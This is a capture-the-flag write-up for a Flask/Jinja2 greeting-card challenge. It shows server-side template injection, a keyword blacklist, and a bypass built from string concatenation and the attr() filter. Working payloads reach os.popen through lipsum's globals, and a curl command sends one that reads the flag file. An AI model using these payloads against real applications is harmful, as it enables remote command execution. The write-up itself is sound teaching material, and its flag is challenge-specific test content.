# Greeting Card - Writeup

**Category:** Web Exploitation  
**Difficulty:** Hard  
**Target:** Flask / Jinja2 web application  
**Flag:** `L3m0n{3cb37dda27b242e6e27034a115d4f438}`

---

### Exploration
The challenge hosts a simple web service that lets you generate personalized greeting cards. There is a query parameter `name` reflected on the screen.

Testing basic injection:
```
http://challenge-ip:5000/?name={{7*7}}
```
The page greeted back:
```
Hello, 49!
```
Classic Server-Side Template Injection (SSTI) in Python's Jinja2 templating engine!

### Encountering the Filter
Naturally, the next reflex is to pop a shell or read files using standard Jinja payloads:
```
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```
Submitting this returns an error message:
> `Blocked keyword detected!`

Looking closer at what triggers the filter, testing individual keywords revealed a blacklist:
- `os`, `popen`, `system`
- `__class__`, `__globals__`, `__builtins__`
- `read`, `request`, `config`

The backend checks if any of these words appear as substrings in the raw input before passing it to `render_template_string`.

### Bypassing Keyword Filtering in Jinja2
To bypass string-matching keyword filters in Jinja2, we can exploit two features:
1. **The `~` operator**: Jinja supports string concatenation via `~`. For example, `'o' ~ 's'` evaluates to the string `'os'` during template evaluation.
2. **The `attr()` filter**: Instead of using dot notation (`object.__globals__`), we can use `object|attr('__glob' ~ 'als__')`. This allows attribute names to be computed dynamically at runtime.

Another hurdle: `request` and `config` are blocked, so we can't use `request.application.__globals__`.
However, `lipsum` (the built-in lorem ipsum generator in Jinja) is available by default and lives in the Python runtime context!

From `lipsum`:
- `lipsum|attr('__glob' ~ 'als__')` gives access to its module globals dictionary.
- Inside globals, there is a reference to the `os` module: `['o' ~ 's']`.
- Inside `os`, we can call `popen`: `|attr('pop' ~ 'en')('cat ' ~ 'flag.txt')`.
- Finally, read the command output: `|attr('rea' ~ 'd')()`.

### Crafting the Final Payload
Chaining everything together without triggering any forbidden strings:
```jinja2
{{ (lipsum|attr('__glob'~'als__'))['o'~'s']|attr('pop'~'en')('cat ' ~ 'flag.txt')|attr('rea'~'d')() }}
```

URL-encoding the payload and submitting it:
```bash
curl -G "http://localhost:5000/" --data-urlencode "name={{ (lipsum|attr('__glob'~'als__'))['o'~'s']|attr('pop'~'en')('cat ' ~ 'flag.txt')|attr('rea'~'d')() }}"
```

Response:
```html
<div class="card">
  <h2>L3m0n{3cb37dda27b242e6e27034a115d4f438}</h2>
</div>
```

Boom! We get the flag directly from `flag.txt`.

## Included Solver

- [solve.py](solve.py)
